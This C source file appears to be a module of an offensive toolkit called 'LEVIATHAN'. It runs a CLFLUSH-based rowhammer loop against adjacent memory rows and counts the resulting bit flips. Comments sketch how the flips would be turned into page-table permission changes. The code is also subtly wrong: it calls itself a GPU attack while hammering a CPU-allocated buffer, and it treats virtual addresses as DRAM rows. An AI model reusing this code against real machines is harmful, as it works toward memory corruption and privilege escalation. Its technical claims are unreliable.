/*
 * LEVIATHAN — GPU ROWHAMMER
 *
 * Exploits DRAM row disturbance on GPU memory by rapidly
 * accessing adjacent rows, causing bit flips in the target row.
 *
 * Math:
 *   DRAM row address: row = (addr >> 13) & 0x7FFF
 *   Row size: 8KB (typical)
 *   Refresh interval: 64ms (standard DDR4)
 *   Attack: access row-1 and row+1 as fast as possible (millions of times)
 *   between refreshes to cause electromagnetic coupling → bit flips
 *   Success rate: ~1 bit flip per 10^7 hammers (depends on row distance)
 */

#include "../include/advanced.h"
#include <intrin.h>

#define HAMMER_ROUNDS 10000000

void ad_gpu_row_hammer(void) {
    /* This attack targets GPU memory (VRAM) or shared system memory
     * used by the GPU. On integrated GPUs (Intel/AMD APUs), the GPU
     * shares system DRAM, making rowhammer feasible. */

    /* Allocate a large buffer (simulating GPU memory) */
    u32 buf_size = 0x100000;  /* 1MB — spans many DRAM rows */
    u8 *buf = (u8 *)VirtualAlloc(NULL, buf_size,
                                 MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!buf) return;

    /* Fill with known pattern */
    memset(buf, 0xAA, buf_size);

    /* Compute row addresses to hammer
     * row = (addr >> 13) — 8KB rows
     * target row: buf + (target_row << 13)
     * aggressor rows: target_row - 1, target_row + 1 */
    u32 target_row = 64;  /* row 64 */
    u32 agg1_row = target_row - 1;
    u32 agg2_row = target_row + 1;

    u8 *agg1 = buf + (agg1_row << 13);
    u8 *agg2 = buf + (agg2_row << 13);
    u8 *target = buf + (target_row << 13);

    /* Save target row content for later comparison */
    u8 target_before[8192];
    memcpy(target_before, target, 8192);

    /* CLFLUSH + hammer pattern */
    for (u32 round = 0; round < HAMMER_ROUNDS; round++) {
        /* Flush aggressor rows from cache */
        _mm_clflush(agg1);
        _mm_clflush(agg2);

        /* Read aggressor rows (triggers DRAM row activation) */
        volatile u8 dummy1 = agg1[0];
        volatile u8 dummy2 = agg2[0];
        (void)dummy1; (void)dummy2;
    }

    /* Check target row for bit flips */
    u32 bit_flips = 0;
    for (u32 i = 0; i < 8192; i++) {
        if (target[i] != target_before[i]) {
            bit_flips++;
            /* Found a flip! In a real exploit:
             * - Map the flipped bit to a page table entry
             * - Use the bit flip to change page permissions
             *   (e.g., flip a Present bit, or flip an NX bit) */
        }
    }

    if (bit_flips > 0) {
        g_state.mod_count += bit_flips;
    }

    VirtualFree(buf, 0, MEM_RELEASE);
}
